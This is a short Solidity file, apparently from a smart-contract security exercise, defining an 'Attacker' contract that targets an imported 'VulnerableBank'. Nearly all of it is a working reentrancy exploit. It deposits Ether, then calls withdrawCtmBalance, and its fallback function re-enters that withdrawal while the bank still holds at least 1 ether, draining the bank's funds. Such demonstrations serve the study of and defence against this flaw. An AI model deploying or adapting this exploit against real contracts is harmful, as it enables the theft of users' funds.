// SPDX-License-Identifier: MIT
pragma solidity 0.5.0;

import "./VulnerableBank.sol";

contract Attacker {
    VulnerableBank public vulnerableBank;

    constructor(address _vulnerableBank) public {
        vulnerableBank = VulnerableBank(_vulnerableBank);
    }

    function attack() public payable {
        require(msg.value > 0);
        vulnerableBank.deposit.value(msg.value)();
        vulnerableBank.withdrawCtmBalance();
    }

    function () external payable {
        if (address(vulnerableBank).balance >= 1 ether) {
            vulnerableBank.withdrawCtmBalance();
        }
    }

    function getBalance() public view returns (uint) {
        return address(this).balance;
    }
}
